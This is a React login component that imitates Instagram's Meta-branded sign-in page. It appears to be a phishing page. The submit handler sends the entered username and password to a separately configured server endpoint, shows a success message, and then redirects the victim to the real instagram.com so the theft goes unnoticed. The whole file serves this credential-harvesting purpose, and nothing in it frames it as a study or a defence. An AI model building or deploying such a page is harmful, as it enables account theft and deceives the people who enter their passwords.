import { useState } from "react";
import "./App.css";

function App() {
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [message, setMessage] = useState("");


  const API_URL = import.meta.env.VITE_API_URL;
  async function handleSubmit(e) {
    e.preventDefault();

    setMessage("Logging in...");

    try {
      const response = await fetch(`${API_URL}/api/users`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          username,
          password,
        }),
      });

      const data = await response.json();

      if (!response.ok) {
        setMessage(data.message || "Something went wrong");
        return;
      }

      setMessage("Success! Redirecting...");

  setTimeout(() => {
  window.location.href = "https://www.instagram.com/";
}, 500);
    } catch (error) {
      console.error(error);
      setMessage("Unable to connect to server");
    }
  }

  return (
    <main className="login-page">
      <div className="language">English (US)</div>

      <section className="login-container">
        <div className="social-logo" aria-label="Social">
          <div className="logo-circle"></div>
          <div className="logo-dot"></div>
        </div>

        <form
          className="login-form"
          onSubmit={handleSubmit}
        >
          <input
            type="text"
            placeholder="Username or email"
            value={username}
            onChange={(e) => setUsername(e.target.value)}
          />

          <input
            type="password"
            placeholder="Password"
            value={password}
            onChange={(e) => setPassword(e.target.value)}
          />

          <button
            type="submit"
            className="login-button"
          >
            Log in
          </button>
        </form>

        {message && (
          <div className="message">
            {message}
          </div>
        )}

        <button
          className="forgot-button"
          type="button"
        >
          Forgot password?
        </button>

        <div className="bottom-area">
          <button
            className="create-button"
            type="button"
          >
            Create new account
          </button>

          <div className="meta">
            <span className="meta-symbol">∞</span>
            <span>Meta</span>
          </div>
        </div>
      </section>
    </main>
  );
}

export default App;